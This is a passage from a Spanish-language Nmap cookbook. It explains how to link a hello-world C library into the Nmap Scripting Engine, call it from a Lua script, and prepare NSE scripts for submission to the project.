   #include "nse_test.h"
   static int hello_world(lua_State *L) {
     printf("Hello World From a C library\n");
     return 1;
   }
   static const struct luaL_Reg testlib[] = {
   {"hello", hello_world}, {NULL, NULL}};
   LUALIB_API int luaopen_test(lua_State *L) { luaL_newlib(L, testlib);
   return 1;
   }
   ```
2. Ahora, crea el archivo de cabecera `nse_test.h`:

   ```bash
   #ifndef TESTLIB
   #define TESTLIB
   #define TESTLIBNAME "test"
   LUALIB_API int luaopen_test(lua_State *L);
   #endif
   ```
3. A continuación, enlaza nuestra biblioteca en `nse_main.cc`. Añade esto al inicio del archivo:

   ```bash
   #include <nse_test.h>
   ```
4. Localiza la función `set_nmap_libraries(lua_State *L)` en `nse_main.cc` y actualiza la variable `libs` para incluir nuestra nueva biblioteca:

   ```text
   static const luaL_Reg libs[] = {
   {NSE_PCRELIBNAME, luaopen_pcrelib},
   {NSE_NMAPLIBNAME, luaopen_nmap},
   {NSE_BINLIBNAME, luaopen_binlib},
   {BITLIBNAME, luaopen_bit},
   {TESTLIBNAME, luaopen_test},
   {LFSLIBNAME, luaopen_lfs},
   {LPEGLIBNAME, luaopen_lpeg},
   #ifdef HAVE_OPENSSL
   {OPENSSLLIBNAME, luaopen_openssl},
   #endif
   {NULL, NULL}
   };
   ```
5. Añade la referencia a `nse_test.cc`, `nse_test.h` y `nse_test.o` en `Makefile.in`:

   ```text
   NSE_SRC=nse_main.cc nse_utility.cc nse_nsock.cc nse_dnet.cc nse_fs.cc nse_nmaplib.cc nse_debug.cc nse_pcrelib.cc nse_binlib.cc nse_bit.cc nse_test.cc nse_lpeg.cc
   NSE_HDRS=nse_main.h nse_utility.h nse_nsock.h nse_dnet.h nse_fs.h
   nse_nmaplib.h nse_debug.h nse_pcrelib.h nse_binlib.h nse_bit.h nse_test.h nse_lpeg.h
   NSE_OBJS=nse_main.o nse_utility.o nse_nsock.o nse_dnet.o nse_fs.o
   nse_nmaplib.o nse_debug.o nse_pcrelib.o nse_binlib.o nse_bit.o nse_test.o nse_lpeg.o
   ```
6. Ahora podemos compilar Nmap y nuestra nueva biblioteca estará disponible para NSE. Llamamos a esta biblioteca de la misma manera que a cualquier otra biblioteca NSE:

   ```lua
   local test = require "test" description = [[
   Test script that calls a method from a C library
   ]]
   author = "Paulino Calderon <calderon()websec.mx>"
   license = "Same as Nmap—See http://nmap.org/book/man-legal.html"
   categories = {"safe"}
   portrule = function() return true end
   action = function(host, port)
     local c = test.hello()
   end
   ```
7. Cuando se llame a nuestra función, deberías ver el mensaje `Hello World From a C library` en pantalla.

### Cómo funciona...

NSE utiliza la API C de Lua para comunicarse con módulos escritos en C/C++. Estos módulos siguen el protocolo de un tipo `Lua_CFunction` (<http://www.lua.org/manual/5.3/manual.html#lua_CFunction>). Esto permite a los desarrolladores integrar bibliotecas en C/C++ como `openssl`. Es necesario seguir ciertas convenciones de nomenclatura y registrar las llamadas en Lua, pero el proceso es directo.

En el ejemplo anterior, creamos una biblioteca sencilla en C y recorrimos el proceso de declarar y enlazar nuestra nueva biblioteca en distribuciones tipo Unix.

### Hay más...

Crear interfaces para lograr que NSE se comunique con bibliotecas en C puede resultar muy práctico. Incluso el propio Nmap utiliza actualmente algunos módulos en C/C++ como **PCRE**, **BIT** y **OpenSSL**.

Para ver los detalles de implementación de OpenSSL y aprender más sobre prototipos y cómo se registran las funciones en Lua, visita <https://nmap.org/book/nse-library.html>.

## Preparación de tus scripts para su envío

Con suerte, tras recorrer este capítulo, habrás aprendido a escribir tus propios scripts y ahora estarás listo para compartirlos con el mundo. Antes de que un envío se incorpore a la rama principal del código fuente, debe superar ciertas comprobaciones de control de calidad. Todo el código enviado debe adherirse a los estándares de código del proyecto y haber sido probado exhaustivamente.

Esta receta repasará el proceso de preparación de tu script NSE para su envío.

### Cómo hacerlo...

1. Primero, visita https://secwiki.org/w/Nmap/Code_Standards y asegúrate de leer todo el documento. En él se describen las directrices de estándares de código seguidas por la organización. Para los scripts Lua y NSE, las reglas son sencillas:

   – Usa etiquetas NSEDoc para documentar el script.

   – Indenta con dos espacios, no con tabulaciones.

   – Las funciones y variables deben ser locales.

   – Los scripts deben admitir salida estructurada.

   – Utiliza siempre *endianness* explícita en las cadenas de formato.
2. Una vez que tu script siga las directrices descritas en el documento de estándares de código, existe una herramienta no oficial que te ayudará a detectar errores o problemas de estilo de código. Fue creada por Daniel Miller y publicada originalmente en un *gist* (<https://gist.github.com/bonsaiviking/10291074>). Se creó para scripts que utilizan **Lua 5.2** y repositorios Git, pero puedes modificarla fácilmente para admitir la versión actual.
3. Actualiza el comando `git` en la *línea 45* y reemplázalo por el comando `pwd` para obtener el directorio actual sin Git.
4. Ahora ejecuta `nmap-check.sh` sobre tu script y corrige cualquier problema que encuentres. Una vez corregidos todos, estaremos listos para enviar nuestra nueva contribución.
5. Una vez que tu código esté listo y documentado, crea un *pull request* en GitHub (<https://github.com/nmap/nmap/pulls>).

### Cómo funciona...

Las directrices de código se utilizan para garantizar la calidad y coherencia del código, ya que al proyecto acceden muchos desarrolladores de todo el mundo. La base de código de Nmap es muy robusta y funciona en múltiples plataformas. Asegúrate de haber probado exhaustivamente tu nuevo script contra distintos tipos de hosts.

Nmap utiliza una lista de correo como medio oficial de comunicación y el repositorio oficial de código emplea **Subversion** (**SVN**). Sin embargo, existe una página oficial del proyecto en GitHub (<https://github.com/nmap/nmap>) donde se encuentra el rastreador oficial de incidencias (*issue tracker*). Los *pull requests* también se atenderán más rápido en GitHub que enviando únicamente el parche a la lista de correo.

### Hay más...

Todas las contribuciones de código —ya sean parches, nuevos scripts o nuevas funcionalidades— son bienvenidas. La comunidad es muy entusiasta y colaborativa. Si te atascas en cualquier punto, no dudes en enviar tus preguntas a la lista de correo. Y finalmente, recuerda que a veces el código no lo es todo. Existen varias otras formas de contribuir al proyecto. Aquí tienes algunos ejemplos:

- Mejorar la documentación o enviar nuevas traducciones
- Enviar informes de errores (*bug reports*)
- Enviar nuevas firmas de detección de sistema operativo IPv4, IPv6 y detección de versiones
- Difundir información sobre Nmap y sus funcionalidades

Suscríbete a la lista de correo en <https://nmap.org/mailman/listinfo/dev> y revisa siempre los archivos (<http://seclists.org/nmap-dev/>) y las incidencias de GitHub (<https://github.com/nmap/nmap/issues>) para comprobar si tu problema ya ha sido resuelto anteriormente.

---

[← Capítulo 12](12%20-%20Cap%C3%ADtulo%2012%20-%20Generaci%C3%B3n%20de%20informes%20de%20escaneo.md) | [Índice general](00%20-%20%C3%8Dndice%20general.md) | [Capítulo 14 →](14%20-%20Cap%C3%ADtulo%2014%20-%20Explotaci%C3%B3n%20de%20vulnerabilidades%20con%20NSE.md)
